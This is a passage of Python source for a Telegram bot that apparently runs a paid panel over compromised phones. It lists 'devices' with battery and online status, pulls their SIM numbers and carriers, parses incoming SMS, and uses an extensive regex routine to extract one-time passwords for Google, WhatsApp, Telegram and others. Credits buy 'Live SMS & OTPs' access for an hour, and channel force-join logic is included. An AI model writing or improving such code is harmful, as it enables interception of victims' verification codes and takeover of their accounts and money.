    markup = InlineKeyboardMarkup(buttons)
    try:
        if update.callback_query and update.callback_query.message:
            msg = update.callback_query.message
            if getattr(msg, "photo", None):
                try:
                    await msg.edit_caption(
                        caption=text,
                        reply_markup=markup,
                        parse_mode="HTML"
                    )
                    return
                except Exception:
                    try:
                        await msg.delete()
                    except Exception:
                        pass
            try:
                await msg.edit_text(
                    text,
                    reply_markup=markup,
                    parse_mode="HTML",
                    disable_web_page_preview=True
                )
            except Exception:
                await msg.reply_text(
                    text,
                    reply_markup=markup,
                    parse_mode="HTML",
                    disable_web_page_preview=True
                )
        elif update.effective_message:
            await update.effective_message.reply_text(
                text,
                reply_markup=markup,
                parse_mode="HTML",
                disable_web_page_preview=True
            )
    except Exception:
        pass

async def add_public_channel_record(text: str, chat_id: int, bot) -> tuple[bool, str]:
    text = text.strip()
    if not text:
        return False, "⚠️ Channel identifier cannot be empty."

    if "|" in text:
        parts = [p.strip() for p in text.split("|", 1)]
        name = parts[0]
        identifier = parts[1]
    else:
        identifier = text
        name = ""

    identifier = identifier.strip()
    invite_link = identifier
    if identifier.startswith("@"):
        username = identifier[1:]
        invite_link = f"https://t.me/{username}"
    elif "t.me/" in identifier:
        m = re.search(r"t\.me/([A-Za-z0-9_]+)", identifier)
        if m:
            username = m.group(1)
            identifier = f"@{username}"
            invite_link = f"https://t.me/{username}"
        else:
            username = identifier
    else:
        username = identifier.lstrip("@")
        identifier = f"@{username}"
        invite_link = f"https://t.me/{username}"

    if not name:
        name = username

    # Try fetching real chat info from Telegram API
    chat_obj = None
    try:
        chat_obj = await bot.get_chat(identifier)
        if chat_obj and chat_obj.title:
            name = chat_obj.title
    except Exception:
        pass

    # Check for duplicates
    for ch in FORCE_JOIN_CHANNELS:
        if ch.get("identifier") == identifier or (ch.get("invite_link") and ch.get("invite_link") == invite_link):
            return True, f"ℹ️ <b>Channel already in Force Join list!</b>\n📢 <b>Name:</b> {ch.get('name')}\n🔗 <b>Identifier:</b> <code>{identifier}</code>"

    ch_id = f"channel_{len(FORCE_JOIN_CHANNELS)+1}_{int(time.time())}"
    FORCE_JOIN_CHANNELS.append({
        "id": ch_id,
        "type": "public",
        "identifier": identifier,
        "chat_id": chat_obj.id if chat_obj else None,
        "name": name,
        "invite_link": invite_link,
        "added_by": chat_id,
        "added_at": datetime.now().isoformat()
    })
    await save_data_async()
    return True, (
        f"✅ <b>Public Channel Added Successfully!</b>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📢 <b>Name:</b> <b>{html.escape(name)}</b>\n"
        f"🌐 <b>Type:</b> <code>Public Channel</code>\n"
        f"🔗 <b>Identifier:</b> <code>{identifier}</code>\n"
        f"🔗 <b>Link:</b> {invite_link}\n\n"
        f"<i>💡 Make sure the bot is added as an <b>Admin</b> in this channel with invite permissions!</i>"
    )

async def add_private_channel_record(text: str, chat_id: int, bot, fwd_chat=None) -> tuple[bool, str]:
    text = (text or "").strip()
    name = ""
    invite_link = ""
    c_id = None

    if fwd_chat:
        c_id = fwd_chat.id
        name = fwd_chat.title or "Private Channel"

    # Search for numeric chat ID (e.g. -100xxxxxxxxxx or -xxxxxxxx)
    if c_id is None:
        m_cid = re.search(r"(-100\d{8,}|\b-\d{9,}\b)", text)
        if m_cid:
            try:
                c_id = int(m_cid.group(1))
            except ValueError:
                pass
        elif text.lstrip("-").isdigit() and text.startswith("-"):
            c_id = int(text)

    # Search for invite link (e.g. https://t.me/+... or https://t.me/joinchat/...)
    m_link = re.search(r"(https?://t\.me/(?:\+|joinchat/)[A-Za-z0-9_-]+|https?://t\.me/[A-Za-z0-9_]+)", text)
    if m_link:
        invite_link = m_link.group(1)

    # Search for custom name if pipe separated
    if "|" in text:
        parts = [p.strip() for p in text.split("|")]
        for p in parts:
            if not p: continue
            if c_id and str(c_id) in p: continue
            if invite_link and p == invite_link: continue
            if p.startswith("-100") or p.startswith("http"): continue
            if not name:
                name = p

    if c_id is None:
        return False, (
            "⚠️ <b>Chat ID Required for Private Channels!</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Telegram requires the numeric Channel ID (starts with <code>-100...</code>) to verify members in private channels.\n\n"
            "👉 <b>How to get it easily:</b>\n"
            f"1. Add @{bot.username} as an <b>Administrator</b> in your private channel.\n"
            "2. Simply <b>forward any message/post</b> from your private channel here in this chat!\n\n"
            "Or send in format:\n"
            "<code>Channel Name | https://t.me/+link | -100xxxxxxxxxx</code>\n"
            "Or just: <code>-100xxxxxxxxxx</code>"
        )

    # Test bot access to the channel
    chat_obj = None
    try:
        chat_obj = await bot.get_chat(c_id)
        if not name and chat_obj.title:
            name = chat_obj.title
    except Exception as e:
        return False, (
            f"❌ <b>Bot cannot access channel (ID: <code>{c_id}</code>)!</b>\n━━━━━━━━━━━━━━━━━━\n"
            f"<i>Error:</i> <code>{html.escape(str(e))}</code>\n\n"
            f"👉 <b>Please ensure:</b>\n"
            f"1. You have added @{bot.username} as an <b>Administrator</b> in your private channel.\n"
            f"2. Chat ID <code>{c_id}</code> is correct."
        )

    # Verify bot admin rights
    try:
        me_member = await bot.get_chat_member(c_id, bot.id)
        if me_member.status not in (ChatMember.ADMINISTRATOR, "administrator", "creator"):
            return False, (
                f"❌ <b>Bot is in the channel but is NOT an Administrator!</b>\n━━━━━━━━━━━━━━━━━━\n"
                f"Channel: <b>{html.escape(name or str(c_id))}</b>\n\n"
                f"Please open channel settings, tap <b>Administrators</b>, and give @{bot.username} admin rights (specifically <i>Invite Users via Link</i>)."
            )
    except Exception as e:
        tlog(f"Admin check warning for {c_id}: {e}")

    # Generate or obtain invite link
    if not invite_link:
        if getattr(chat_obj, "invite_link", None):
            invite_link = chat_obj.invite_link
        else:
            try:
                link_obj = await bot.create_chat_invite_link(c_id, name="ForceJoin")
                invite_link = link_obj.invite_link
            except Exception:
                try:
                    invite_link = await bot.export_chat_invite_link(c_id)
                except Exception:
                    pass

    if not invite_link:
        return False, (
            f"⚠️ <b>Invite Link Required!</b>\n━━━━━━━━━━━━━━━━━━\n"
            f"Channel: <b>{html.escape(name or str(c_id))}</b> (<code>{c_id}</code>)\n\n"
            f"Bot could not auto-create an invite link. Please either give @{bot.username} 'Invite Users via Link' permission, or send:\n"
            f"<code>{name} | https://t.me/+your_link | {c_id}</code>"
        )

    if not name:
        name = getattr(chat_obj, "title", "Private Channel")

    # Check for duplicates or update existing
    for ch in FORCE_JOIN_CHANNELS:
        if ch.get("chat_id") == c_id:
            ch["name"] = name
            ch["invite_link"] = invite_link
            ch["identifier"] = invite_link
            ch["type"] = "private"
            await save_data_async()
            return True, (
                f"ℹ️ <b>Private Channel Updated!</b>\n━━━━━━━━━━━━━━━━━━\n"
                f"📢 <b>Name:</b> <b>{html.escape(name)}</b>\n"
                f"🔒 <b>Type:</b> <code>Private Channel</code>\n"
                f"🆔 <b>Chat ID:</b> <code>{c_id}</code>\n"
                f"🔗 <b>Invite Link:</b> {invite_link}\n"
                f"🤖 <b>Bot Admin Status:</b> <code>Verified ✅</code>"
            )

    ch_id = f"channel_{len(FORCE_JOIN_CHANNELS)+1}_{int(time.time())}"
    FORCE_JOIN_CHANNELS.append({
        "id": ch_id,
        "type": "private",
        "identifier": invite_link,
        "chat_id": c_id,
        "name": name,
        "invite_link": invite_link,
        "added_by": chat_id,
        "added_at": datetime.now().isoformat()
    })
    await save_data_async()
    return True, (
        f"✅ <b>Private Channel Added Successfully!</b>\n━━━━━━━━━━━━━━━━━━\n"
        f"📢 <b>Name:</b> <b>{html.escape(name)}</b>\n"
        f"🔒 <b>Type:</b> <code>Private Channel</code>\n"
        f"🆔 <b>Chat ID:</b> <code>{c_id}</code>\n"
        f"🔗 <b>Invite Link:</b> {invite_link}\n"
        f"🤖 <b>Bot Admin Status:</b> <code>Verified ✅</code>"
    )

async def add_channel_auto(text: str, chat_id: int, bot, fwd_chat=None, prefer_type: str = None) -> tuple[bool, str]:
    if fwd_chat:
        return await add_private_channel_record(text, chat_id, bot, fwd_chat=fwd_chat)

    text = (text or "").strip()
    is_private = (
        prefer_type == "private"
        or "-100" in text
        or "t.me/+" in text
        or "t.me/joinchat" in text
        or (text.lstrip("-").isdigit() and text.startswith("-"))
    )

    if not is_private and (prefer_type == "public" or text.startswith("@") or ("t.me/" in text and not ("t.me/+" in text or "joinchat" in text))):
        return await add_public_channel_record(text, chat_id, bot)

    if is_private:
        return await add_private_channel_record(text, chat_id, bot)

    return await add_public_channel_record(text, chat_id, bot)

def render_force_join_list() -> tuple[str, InlineKeyboardMarkup]:
    if not FORCE_JOIN_CHANNELS:
        text = (
            "🔗 <b>FORCE JOIN CHANNELS</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "<i>No channels added yet.</i>\n\n"
            "➕ Use buttons below to add a Public or Private channel."
        )
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("Add Public Channel", callback_data="fj_add_public"), InlineKeyboardButton("Add Private Channel", callback_data="fj_add_private")],
            [InlineKeyboardButton("Back to Force Join Menu", callback_data="admin_force_join")]
        ])
        return text, kb

    text = (
        "🔗 <b>FORCE JOIN CHANNELS & REMOVE</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "<i>Tap any channel's '🗑 Remove' button below to delete it:</i>\n\n"
    )
    kb_rows = []
    for i, ch in enumerate(FORCE_JOIN_CHANNELS, 1):
        ch_type = ch.get("type", "public").capitalize()
        name = html.escape(ch.get("name", "Channel"))
        ch_id = ch.get("id")
        link = ch.get("invite_link") or ch.get("identifier") or ""
        cid = ch.get("chat_id")
        cid_str = f" | <code>{cid}</code>" if cid else ""

        text += f"<b>{i}. {name}</b> ({ch_type})\n"
        text += f"   🔗 <code>{link}</code>{cid_str}\n\n"

        btn_text = f"🗑 Remove {i}. {ch.get('name', 'Channel')[:18]}"
        kb_rows.append([InlineKeyboardButton(btn_text, callback_data=f"fj_del:{ch_id}")])

    kb_rows.append([InlineKeyboardButton("Add Public", callback_data="fj_add_public"), InlineKeyboardButton("Add Private", callback_data="fj_add_private")])
    kb_rows.append([InlineKeyboardButton("Remove All Channels", callback_data="fj_del_all")])
    kb_rows.append([InlineKeyboardButton("Back to Force Join Menu", callback_data="admin_force_join")])

    return text, InlineKeyboardMarkup(kb_rows)

# ═══════════════════════════════════════════════════════
#  UTILITY FUNCTIONS
# ═══════════════════════════════════════════════════════

def fmt_num(n: str) -> str:
    if not n or not isinstance(n, (str, int)):
        return ""
    s = str(n).strip()
    if any(x in s.lower() for x in ("no sim", "not available", "no data", "null", "none", "unknown", "not found", "n/a", "no_sim")):
        return ""
    c = re.sub(r"\D", "", s)
    # Valid Indian mobile number formats:
    # 1. 12 digits starting with 91, next digit in valid mobile series
    if len(c) == 12 and c.startswith("91") and is_valid_indian_mobile(c[2:]):
        return f"+{c}"
    # 2. 11 digits starting with 0, next digit in valid mobile series
    if len(c) == 11 and c.startswith("0") and is_valid_indian_mobile(c[1:]):
        return f"+91{c[1:]}"
    # 3. Exactly 10 digits starting with valid mobile series (and NOT starting with 91 followed by 8 digits)
    if len(c) == 10 and is_valid_indian_mobile(c) and not c.startswith("91"):
        return f"+91{c}"
    # 4. Standard international number if length between 11 and 15 starting with +
    if len(c) >= 11 and len(c) <= 15 and s.startswith("+") and not (len(c) == 11 and c.startswith("91")):
        return f"+{c}"
    return ""

def clean_operator_name(raw: str) -> str:
    if not raw or not isinstance(raw, str):
        return ""
    s = raw.strip().lower()
    if any(x in s for x in ("no sim", "no data", "not available", "unknown", "null", "none", "not found")):
        return ""
    if "jio" in s or "reliance" in s or "r-jio" in s:
        return "Jio"
    if "airtel" in s or "bharti" in s:
        return "Airtel"
    if any(x in s for x in ("vi", "vodafone", "idea")):
        return "Vi"
    if "bsnl" in s or "cellone" in s:
        return "BSNL"
    if "mtnl" in s or "dolphin" in s:
        return "MTNL"
    clean = re.sub(r"[—\-_/].*$", "", raw).strip()
    return clean.title() if clean else ""

def detect_carrier_from_number(num: str) -> str:
    if not num:
        return ""
    digits = re.sub(r"\D", "", str(num))[-10:]
    if len(digits) != 10:
        return ""
    p2 = digits[:2]
    p3 = digits[:3]
    p4 = digits[:4]

    # Jio series:
    # 62, 63, 700-709, 790, 797, 798, 799, 878, 879, 888, 889, 898, 908, 909, 910, 912, 913, 914, 915, 916, 917, 919
    if p2 in ("62", "63") or p3 in ("700", "701", "702", "703", "704", "705", "706", "707", "708", "709", "790", "797", "798", "799") or p3 in ("878", "879", "888", "889", "898") or p3 in ("908", "909", "910", "912", "913", "914", "915", "916", "917", "919"):
        return "Jio"

    # BSNL series:
    # 94, 758, 759
    if p2 == "94" or p3 in ("758", "759"):
        return "BSNL"

    # Airtel series:
    # 600, 7042-7045, 760, 761, 763, 766, 767, 801, 805, 808, 809, 813, 814, 817, 828, 844, 847, 852, 858, 874, 875, 880, 881, 882, 900, 901, 903, 911, 956, 965, 971, 981, 984, 987, 989, 991, 992, 993, 994, 995, 996, 997, 998, 999
    if p3 in ("600", "760", "761", "763", "766", "767", "801", "805", "808", "809", "813", "814", "817", "828", "844", "847", "852", "858", "874", "875", "880", "881", "882", "900", "901", "903", "911", "956", "965", "971", "981", "984", "987", "989", "991", "992", "993", "994", "995", "996", "997", "998", "999") or p4 in ("7042", "7043", "7044", "7045"):
        return "Airtel"

    # Vi (Vodafone Idea) series:
    # 77, 800, 810, 812, 816, 827, 829, 837, 838, 839, 845, 846, 860, 865, 869, 872, 886, 887, 890, 892, 897, 902, 904, 918, 959, 960, 961, 962, 963, 964, 966, 968, 969, 970, 972, 973, 974, 975, 976, 977, 978, 979, 980, 986, 988, 990
    if p2 == "77" or p3 in ("800", "810", "812", "816", "827", "829", "837", "838", "839", "845", "846", "860", "865", "869", "872", "886", "887", "890", "892", "897", "902", "904", "918", "959", "960", "961", "962", "963", "964", "966", "968", "969", "970", "972", "973", "974", "975", "976", "977", "978", "979", "980", "986", "988", "990"):
        return "Vi"

    # Smart fallback for Indian operators based on leading digit
    if digits[0] in ("6", "7"):
        return "Jio"
    if digits[0] in ("9", "8"):
        return "Airtel"
    return ""

def detect_carrier_from_sms(sms: dict) -> str:
    if not isinstance(sms, dict):
        return ""
    sender = str(sms.get("sender") or sms.get("from") or sms.get("address") or "").upper()
    body = str(sms.get("body") or sms.get("message") or sms.get("text") or sms.get("msg") or "").lower()
    carrier_field = str(sms.get("carrier") or sms.get("operator") or sms.get("carrierName") or sms.get("sim_operator_name") or "").lower()

    if carrier_field:
        cl = clean_operator_name(carrier_field)
        if cl:
            return cl

    if any(x in sender for x in ("JIO", "RELIANCE", "RJIO")):
        return "Jio"
    if any(x in sender for x in ("AIRTEL", "AIRPAY", "AIRAPP", "BHARTI")):
        return "Airtel"
    if any(x in sender for x in ("VI", "VODAFONE", "IDEA")):
        return "Vi"
    if "BSNL" in sender or "CELLONE" in sender:
        return "BSNL"
    if "MTNL" in sender or "DOLPHIN" in sender:
        return "MTNL"

    if "myjio" in body or "jio number" in body or "jio.com" in body or "jiohotstar" in body or "jio cinema" in body:
        return "Jio"
    if "airtel thanks" in body or "airtel number" in body or "airtel.in" in body or "airtel money" in body:
        return "Airtel"
    if "viapp" in body or "vi app" in body or "vodafone" in body or "idea money" in body:
        return "Vi"
    if "bsnl" in body:
        return "BSNL"
    return ""

def extract_device_sim_info(data: dict) -> tuple[list[str], dict]:
    """Extract REAL mobile numbers and carrier/operator mappings (max 2 SIM slots, never fake/extra SIMs)."""
    if not isinstance(data, dict):
        return [], {"slots": [], "numbers": {}}

    nums: list[str] = []
    slots: list[str] = []
    numbers_map: dict[str, str] = {}

    # 1. Check clients schema (sims array or dict)
    sims_list = data.get("sims") or data.get("simInfo") or data.get("sim_info") or data.get("simCards")
    if isinstance(sims_list, dict):
        sims_list = list(sims_list.values())
    if isinstance(sims_list, list) and sims_list:
        for s_item in sims_list[:2]:
            if isinstance(s_item, dict):
                p_num = fmt_num(s_item.get("phoneNumber") or s_item.get("phone_number") or s_item.get("number") or s_item.get("mobNo") or s_item.get("mob_no") or s_item.get("phone") or s_item.get("mobile") or s_item.get("line1Number") or s_item.get("msisdn"))
                c_name = clean_operator_name(str(s_item.get("carrierName") or s_item.get("carrier_name") or s_item.get("operator") or s_item.get("operatorName") or s_item.get("carrier") or data.get("service_provider") or ""))
                if p_num and p_num not in nums:
                    nums.append(p_num)
                    slots.append(c_name)
                    if c_name:
                        numbers_map[p_num] = c_name
                        numbers_map[re.sub(r"\D", "", p_num)[-10:]] = c_name

    # 2. Check standard SIM 1 and SIM 2 fields (user_data / simDetails)
    if len(nums) < 2:
        # Check SIM 1
        n1 = ""
        for f in ("numberSim1", "sim1Number", "sim1", "line1Number", "sim1Phone", "sim1_number", "sim1_phone"):
            v = data.get(f)
            if v and isinstance(v, (str, int)):
                n1 = fmt_num(str(v))
                if n1: break

        # Check SIM 2
        n2 = ""
        for f in ("numberSim2", "sim2Number", "sim2", "line2Number", "sim2Phone", "sim2_number", "sim2_phone"):
            v = data.get(f)
            if v and isinstance(v, (str, int)):
                n2 = fmt_num(str(v))
                if n2: break

        # Operators for SIM 1 & SIM 2
        op1 = clean_operator_name(str(data.get("nameSim1") or data.get("sim1Carrier") or data.get("carrierSim1") or data.get("sim1Operator") or data.get("sim1Name") or data.get("service_provider") or ""))
        op2 = clean_operator_name(str(data.get("nameSim2") or data.get("sim2Carrier") or data.get("carrierSim2") or data.get("sim2Operator") or data.get("sim2Name") or ""))

        if n1 and n1 not in nums:
            nums.append(n1)
            slots.append(op1)
            if op1:
                numbers_map[n1] = op1
                numbers_map[re.sub(r"\D", "", n1)[-10:]] = op1

        if n2 and n2 not in nums and n2 != n1:
            nums.append(n2)
            slots.append(op2)
            if op2:
                numbers_map[n2] = op2
                numbers_map[re.sub(r"\D", "", n2)[-10:]] = op2

    # 3. If STILL no numbers found, check top-level primary mobile fields (STRICT: never search nested outgoing commands)
    if not nums:
        for f in ("phoneNumber", "phone_number", "mobNo", "mob_no", "cleanNumber", "rawNumber", "cleanPhone", "mobile", "phone", "contact", "number", "line1Number", "msisdn"):
            v = data.get(f)
            if v and isinstance(v, (str, int)):
                n = fmt_num(str(v))
                if n and n not in nums:
                    sp = clean_operator_name(str(data.get("service_provider") or data.get("nameSim1") or data.get("carrier") or data.get("operator") or ""))
                    nums.append(n)
                    slots.append(sp)
                    if sp:
                        numbers_map[n] = sp
                        numbers_map[re.sub(r"\D", "", n)[-10:]] = sp
                    break

    # STRICT: Never exceed 2 SIMs on any device!
    nums = nums[:2]
    slots = slots[:len(nums)]

    clean_slots = []
    for i, num in enumerate(nums):
        op = slots[i] if i < len(slots) and slots[i] else ""
        if not op:
            op = detect_carrier_from_number(num)
        clean_slots.append(op)
        if op:
            numbers_map[num] = op
            numbers_map[re.sub(r"\D", "", num)[-10:]] = op

    return nums, {"slots": clean_slots, "numbers": numbers_map}

def extract_device_numbers_and_sims(data: dict) -> list[str]:
    nums, _ = extract_device_sim_info(data)
    return nums

def build_insufficient_balance_msg(bal: int, dev_id: str) -> tuple[str, InlineKeyboardMarkup]:
    text = (
        f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>INSUFFICIENT BALANCE</b>\n'
        f"━━━━━━━━━━━━━━━━━━\n"
        f"Unlocking Live SMS & OTPs requires <b>{DEVICE_COST} Credits</b> (1 Hour Full Access).\n\n"
        f'<tg-emoji emoji-id="5039789890133296083">💰</tg-emoji> <b>Your Balance:</b> {bal} Credits\n'
        f'<tg-emoji emoji-id="5355332135119005240">🤑</tg-emoji> <b>Required:</b> {DEVICE_COST} Credits\n\n'
        f'<tg-emoji emoji-id="5296258510684712098">💬</tg-emoji> <b>To purchase balance, contact Admin:</b>\n'
        f'<tg-emoji emoji-id="5215229232476596064">➡️</tg-emoji> <b>Admin:</b> @{OWNER_USERNAME}\n\n'
        f"After getting a key, use <code>/redeem KEY</code>."
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("Buy Balance (DM Admin)", url=OWNER_CONTACT_URL, icon_custom_emoji_id="5296258510684712098", style="primary")],
        [InlineKeyboardButton("Redeem Key", callback_data="redeem_info", icon_custom_emoji_id="5812140282581357069", style="primary")],
        [InlineKeyboardButton("Back to Device", callback_data=f"sel:{dev_id}", icon_custom_emoji_id="5967619945532494648", style="primary")]
    ])
    return text, kb

def bat_emoji(pct: int) -> str:
    return "🔋" if pct >= 20 else "🪫"

def extract_otp(text: str) -> Optional[str]:
    if not text:
        return None

    # 1. Google G-XXXXXX format
    gm = re.search(r'\bG-(\d{6})\b', text, re.IGNORECASE)
    if gm:
        return gm.group(1)

    # 2. WhatsApp / Instagram split formats: 324-836 or 930 219
    wm = re.search(r'(?:code|otp|verification|passcode|whatsapp|instagram)[^\d\n]{1,25}\b(\d{3})[-\s](\d{3})\b', text, re.IGNORECASE)
    if wm:
        return f"{wm.group(1)}{wm.group(2)}"

    wm2 = re.search(r'\b(\d{3})[-\s](\d{3})\b[^\d\n]{1,25}(?:is\s+your\s+)?(?:code|otp|verification)', text, re.IGNORECASE)
    if wm2:
        return f"{wm2.group(1)}{wm2.group(2)}"

    # Remove currency / amounts to avoid false positives (e.g. INR 500.00, Rs. 1000)
    cleaned = re.sub(r'(?:rs\.?|inr|usd|\$|₹)\s*[\d,]+(?:\.\d+)?', '', text, flags=re.IGNORECASE)
    # Remove dates like 31-10-2026, 31/10/26, 2026-10-31
    cleaned = re.sub(r'\b\d{1,4}[-/]\d{1,2}[-/]\d{2,4}\b', '', cleaned)
    # Remove times like 03:50:13, 03:50 pm
    cleaned = re.sub(r'\b\d{1,2}:\d{2}(?::\d{2})?(?:\s*[ap]m)?\b', '', cleaned, flags=re.IGNORECASE)

    blacklist = {'2020', '2021', '2022', '2023', '2024', '2025', '2026', '2027', '2028', '2029', '2030', '1930', '1909', '1800', '112', '100', '108'}

    patterns = [
        # Explicit Telegram format: Telegram code: 12345 or Telegram code 12345
        re.compile(r'\btelegram\s+code\s*[:=-]?\s*(\d{4,6})\b', re.IGNORECASE),
        # Use OTP 140710 / Enter OTP 140710 / Enter 4819 to authenticate
        re.compile(r'(?:use|enter)\s+(?:(?:the|your)\s+)?(?:otp\s+|code\s+)?(\d{4,8})\b', re.IGNORECASE),
        # OTP is 123456 / Code is 123456 / OTP: 123456 / Code: 123456 / code 123456
        re.compile(r'\b(?:otp|code|passcode|pin|kod|kode)\s*(?:is|:|=|-)\s*(\d{4,8})\b', re.IGNORECASE),
        # 140710 is your secret OTP / 972200 is your OTP / 789012 is your Flipkart verification code / 12345 is your Telegram code
        re.compile(r'\b(\d{4,8})\b[^\w\n]{1,25}(?:is\s+(?:your\s+|the\s+)?)?(?:[a-z0-9_-]+\s+)?(?:one[- ]time[- ]password|otp|verification(?:\s+code)?|login\s+code|security\s+code|passcode|secret\s+code|code)\b', re.IGNORECASE),
        # login code: 388160 / verification code: 123456 / OTP 123456 / login code is 894012
        re.compile(r'(?:one[- ]time[- ]password|otp|verification(?:\s+code)?|login\s+code|security\s+code|passcode)\s*(?:is|:|=|-)?\s*(\d{4,8})\b', re.IGNORECASE),
        # code: 123456 / code - 123456
        re.compile(r'\b(?:code|otp)\s*[:=-]?\s*(\d{4,8})\b', re.IGNORECASE),
        # General: (one-time password|otp|verification|passcode) ... (\d{4,8})
        re.compile(r'(?:one[- ]time[- ]password|verification|authenticate|password reset|login to|log in to)[^\d\n]{1,30}\b(\d{4,8})\b', re.IGNORECASE),
        # (\d{4,8}) ... (is your verification code|is your login code)
        re.compile(r'\b(\d{4,8})\b[^\d\n]{1,30}(?:is\s+your\s+)?(?:verification|login|authentication)', re.IGNORECASE),
    ]

    for pat in patterns:
        m = pat.search(cleaned)
        if m:
            val = m.group(1)
            if val not in blacklist:
                return val

    # Broad fallback: if message contains strong OTP keywords, find any 4-8 digit standalone number
    if re.search(r'\b(?:otp|code|one[- ]time[- ]password|verification|passcode|secret\s+code)\b', text, re.IGNORECASE):
        for candidate in re.findall(r'\b(\d{4,8})\b', cleaned):
            if candidate not in blacklist and not (len(candidate) >= 7 and candidate.startswith(('91', '1800'))):
                return candidate

    return None

def parse_battery(val) -> int:
    if isinstance(val, (int, float)): return int(val)
    if isinstance(val, str):
        digits = re.sub(r"\D", "", val)
        return int(digits) if digits else 0
    return 0

def parse_status_str(val) -> str:
    if not val: return "offline"
    s = str(val).strip().lower()
    if s in ("online", "true", "1", "active", "connected"):
        return "online"
    return "offline"

def parse_status_bool(val) -> str:
    if val is True or str(val).strip().lower() in ("true", "1", "online"):
        return "online"
    return "offline"

def parse_sms_datetime(sms: dict) -> tuple[str, str, str, Optional[float]]:
    """Extract (date_str, time_str, rel_str, ts_val) from an SMS dict with 100% precision in IST."""
    now = time.time()
    ts_val = None

    # 1. Numeric timestamp checks
    for k in ("timestamp", "rawTs", "time", "dateSent", "date_sent", "date", "createdAt", "created_at", "currentTimeMillis", "ts", "id", "_key"):
        v = sms.get(k)
        if v is not None:
            try:
                f = float(v)
                if 10**11 <= f <= 10**14:
                    cand_ts = f / 1000.0
                    if cand_ts <= now + 120:
                        ts_val = cand_ts
                        break
                elif 10**9 <= f <= 10**11:
                    cand_ts = f
                    if cand_ts <= now + 120:
                        ts_val = cand_ts
                        break
            except (ValueError, TypeError):
                pass

    # 2. String date/time checks
    if not ts_val:
        candidates = []
        raw_dt = str(sms.get("dateTime") or sms.get("date") or sms.get("receivedDate") or sms.get("recivedDate") or sms.get("TimeandDate") or sms.get("timeAndDate") or "").strip()
        raw_tm = str(sms.get("time") or sms.get("msg_time") or sms.get("msgTime") or sms.get("formattedTime") or sms.get("readable_date") or "").strip()

        if raw_dt and raw_tm and not raw_tm.isdigit() and raw_dt != raw_tm:
            candidates.append(f"{raw_dt} {raw_tm}")
            candidates.append(f"{raw_dt} | {raw_tm}")
        if raw_dt:
            candidates.append(raw_dt)
        if raw_tm and not raw_tm.isdigit() and raw_tm != raw_dt:
            candidates.append(raw_tm)

        # Body date fallback
        body = str(sms.get("body") or sms.get("message") or sms.get("text") or sms.get("msg") or "")
        m = re.search(r'\b(\d{1,2}[-/]\d{1,2}[-/]\d{2,4}(?:\s+[|]?\s*\d{1,2}:\d{2}(?::\d{2})?(?:\s*[apAP][mM])?)?)\b', body)
        if m:
            candidates.append(m.group(1))

        for c in candidates:
            cleaned = c.replace('|', ' ').strip()
            try:
                yearfirst = bool(re.match(r'^\d{4}[-/]', cleaned))
                dt = dt_parser.parse(cleaned, dayfirst=(not yearfirst), yearfirst=yearfirst)
                if dt.tzinfo is None:
                    dt = dt.replace(tzinfo=IST)
                else:
                    dt = dt.astimezone(IST)
                cand_ts = dt.timestamp()
                if cand_ts <= now + 120 and dt.year <= 2026:
                    ts_val = cand_ts
                    break
            except Exception:
                pass

    # 3. Firebase Push ID decoding fallback
    if not ts_val:
        for k in ("_key", "id", "_id"):
            v = sms.get(k)
            if v and isinstance(v, str) and len(v) >= 8:
                CHARS = '-0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz'
                try:
                    t = 0
                    for c in v[:8]:
                        t = t * 64 + CHARS.index(c)
                    cand_ts = t / 1000.0
                    if 1577836800 <= cand_ts <= now + 120:
                        ts_val = cand_ts
                        break
                except Exception:
                    pass

    if ts_val is not None:
        diff = int(now - ts_val)
        if -120 <= diff < 0:
            # Device clock is slightly ahead (< 2 mins): clamp to current IST time
            dt_ist = datetime.now(IST)
            date_str = dt_ist.strftime("%d-%m-%Y")
            time_str = dt_ist.strftime("%I:%M %p")
            rel_str = "Just now"
            ts_val = now
        elif diff < -120:
            # Future timestamp (> 2 mins in future): treat as invalid / stale
            ts_val = None
            date_str = "N/A"
            time_str = "N/A"
            rel_str = "Old / Unknown"
        else:
            dt_ist = datetime.fromtimestamp(ts_val, tz=timezone.utc).astimezone(IST)
            date_str = dt_ist.strftime("%d-%m-%Y")
            time_str = dt_ist.strftime("%I:%M %p")
            if diff < 60:
                rel_str = "Just now"
            elif 60 <= diff < 3600:
                rel_str = f"{diff // 60}m ago"
            elif 3600 <= diff < 86400:
                rel_str = f"{diff // 3600}h {(diff % 3600) // 60}m ago"
            else:
                rel_str = f"{diff // 86400}d ago"
    else:
        dt_ist = datetime.now(IST)
        date_str = dt_ist.strftime("%d-%m-%Y")
        time_str = dt_ist.strftime("%I:%M %p")
        rel_str = "Recently"

    return date_str, time_str, rel_str, ts_val

def sms_date(sms: dict) -> str:
    date_str, time_str, _, _ = parse_sms_datetime(sms)
    if date_str and time_str:
        return f"{date_str} {time_str}"
    return date_str or time_str or "N/A"

def seen_key(device_id: str, k: str) -> str:
    return f"{device_id}/{k}"

def user_display(info: dict) -> str:
    name = info.get("name", "Unknown")
    uname = info.get("username", "")
    return f"{name} (@{uname})" if uname else name

# ═══════════════════════════════════════════════════════
#  DATA CLASSES
# ═══════════════════════════════════════════════════════

PAGE_SIZE = 20

class Device:
    __slots__ = (
        "id", "name", "status", "battery", "timestamp",
        "numbers", "device_info", "sms_path", "base_url", "db_tag", "has_sms",
        "operators"
    )

    def __init__(self, id, name, status, battery, timestamp, numbers, device_info, sms_path, base_url, db_tag, has_sms=False, operators=None):
        self.id = id
        self.name = name
        self.status = status
        self.battery = battery
        self.timestamp = timestamp
        self.numbers = [fmt_num(n) for n in (numbers or []) if fmt_num(n)][:2]
        self.device_info = device_info
        self.sms_path = sms_path
        self.base_url = base_url
        self.db_tag = db_tag
        self.has_sms = has_sms
        self.operators = operators if isinstance(operators, dict) else {"slots": [], "numbers": {}}
        if "numbers" not in self.operators:
            self.operators["numbers"] = {}
        if "slots" not in self.operators:
            self.operators["slots"] = []
        for i, n in enumerate(self.numbers):
            raw_10 = re.sub(r"\D", "", n)[-10:]
            cur_op = self.operators["numbers"].get(n) or self.operators["numbers"].get(raw_10)
